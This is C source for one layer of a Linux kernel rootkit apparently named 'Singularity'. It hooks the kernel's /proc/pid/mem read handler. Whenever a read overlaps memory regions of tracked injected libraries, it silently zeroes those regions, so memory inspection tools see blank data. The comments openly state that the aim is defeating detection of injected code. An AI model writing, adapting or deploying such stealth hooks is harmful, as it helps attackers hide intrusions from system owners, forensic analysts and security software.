// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: /proc/pid/mem Read Filtering
 * 
 * CRITICAL LAYER - Direct memory reading via /proc/pid/mem is a primary
 * detection vector for injected libraries. Complete zeroing of injected
 * memory regions required.
 */

#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/mm.h>
#include <linux/sched.h>
#include <linux/sched/mm.h>
#include "singularity_core.h"

// ============================================================================
// Memory Read Filtering with VMA Tracking
// ============================================================================

static ssize_t (*orig_mem_read)(struct file *file, char __user *buf,
				size_t count, loff_t *ppos);

static pid_t get_pid_from_mem_file(struct file *file)
{
	struct dentry *parent;
	int pid = 0;

	if (!file || !file->f_path.dentry)
		return 0;
	parent = file->f_path.dentry->d_parent;
	if (!parent || !parent->d_name.name)
		return 0;
	if (kstrtoint(parent->d_name.name, 10, &pid) < 0)
		return 0;
	return (pid_t)pid;
}

// Enhanced memory read with full VMA overlap detection
static ssize_t hooked_mem_read(struct file *file, char __user *buf,
			       size_t count, loff_t *ppos)
{
	struct mem_clear_range {
		unsigned long off;
		unsigned long len;
	};
	ssize_t rc;
	pid_t pid;
	unsigned long read_start, read_end;
	struct mem_clear_range *ranges;
	size_t nr_ranges = 0, i;
	struct sg_entry *e;
	unsigned long irq_flags;
	struct mm_struct *mm;
	struct vm_area_struct *vma;
	bool vma_found = false;

	if (!orig_mem_read)
		return -EINVAL;

	rc = orig_mem_read(file, buf, count, ppos);
	if (rc <= 0 || !ppos)
		return rc;

	pid = get_pid_from_mem_file(file);
	if (!sg_gate_entry(pid, current->tgid, HK_FLAG_MEM))
		return rc;

	// Get the target process's mm for VMA verification
	{
		struct pid *pidp = find_get_pid(pid);
		struct task_struct *task = pidp ? get_pid_task(pidp, PIDTYPE_PID) : NULL;

		mm = task ? get_task_mm(task) : NULL;
		if (task)
			put_task_struct(task);
		if (pidp)
			put_pid(pidp);
	}
	if (!mm)
		return rc;

	ranges = kmalloc_array(SG_MAX_ENTRIES, sizeof(*ranges), GFP_KERNEL);
	if (!ranges) {
		mmput(mm);
		return rc;
	}

	read_end = (unsigned long)*ppos;
	read_start = read_end - (unsigned long)rc;

	spin_lock_irqsave(&g_entries_lock, irq_flags);
	list_for_each_entry(e, &g_entries, list) {
		if (e->pid != pid || !(e->flags & HK_FLAG_MEM) || e->size == 0)
			continue;

		// Verify against actual VMAs in the target process
		vma_found = false;
		sg_mmap_read_lock(mm);
		for (vma = mm->mmap; vma; vma = vma->vm_next) {
			if (vma->vm_start >= e->base && vma->vm_end <= e->base + e->size) {
				vma_found = true;
				break;
			}
		}
		sg_mmap_read_unlock(mm);

		if (!vma_found)
			continue;

		unsigned long ov_start = max(read_start, e->base);
		unsigned long ov_end = min(read_end, e->base + e->size);
		if (ov_start < ov_end && nr_ranges < SG_MAX_ENTRIES) {
			ranges[nr_ranges].off = ov_start - read_start;
			ranges[nr_ranges].len = ov_end - ov_start;
			nr_ranges++;
		}
	}
	spin_unlock_irqrestore(&g_entries_lock, irq_flags);

	mmput(mm);

	// Zero out the overlapping regions
	for (i = 0; i < nr_ranges; i++) {
		if (clear_user(buf + ranges[i].off, ranges[i].len))
			;
	}
	if (nr_ranges > 0)
		sg_forensic_log(current->pid, "proc_mem", "zeroed_read", (int)nr_ranges);

	kfree(ranges);
	return rc;
}

// ============================================================================
// Enhanced pid resolution with caching
// ============================================================================

static DEFINE_SPINLOCK(g_mem_pid_lock);
static struct {
	pid_t pid;
	unsigned long ino;
} g_mem_pid_cache[16];

static pid_t get_pid_from_mem_file_cached(struct file *file)
{
	struct dentry *parent;
	int pid = 0;
	unsigned long ino = 0;
	unsigned long irq_flags;
	int i;

	if (!file || !file->f_path.dentry)
		return 0;
	parent = file->f_path.dentry->d_parent;
	if (!parent || !parent->d_name.name)
		return 0;
	if (kstrtoint(parent->d_name.name, 10, &pid) < 0)
		return 0;

	if (d_inode(parent))
		ino = d_inode(parent)->i_ino;

	spin_lock_irqsave(&g_mem_pid_lock, irq_flags);
	for (i = 0; i < ARRAY_SIZE(g_mem_pid_cache); i++) {
		if (g_mem_pid_cache[i].pid == pid && g_mem_pid_cache[i].ino == ino) {
			spin_unlock_irqrestore(&g_mem_pid_lock, irq_flags);
			return pid;
		}
	}
	// Add to cache
	for (i = 0; i < ARRAY_SIZE(g_mem_pid_cache); i++) {
		if (g_mem_pid_cache[i].pid == 0) {
			g_mem_pid_cache[i].pid = pid;
			g_mem_pid_cache[i].ino = ino;
			break;
		}
	}
	spin_unlock_irqrestore(&g_mem_pid_lock, irq_flags);

	return (pid_t)pid;
}

// ============================================================================
// Installation
// ============================================================================

int l6_mem_install(void)
{
	if (!g_syms.mem_fops)
		return -ENOENT;
	memset(g_mem_pid_cache, 0, sizeof(g_mem_pid_cache));
	return sg_install_hook("l6_mem", SG_HOOK_FNPTR,
			       &g_syms.mem_fops->read, hooked_mem_read,
			       (void **)&orig_mem_read);
}

void l6_mem_uninstall(void)
{
	sg_uninstall_hook("l6_mem");
}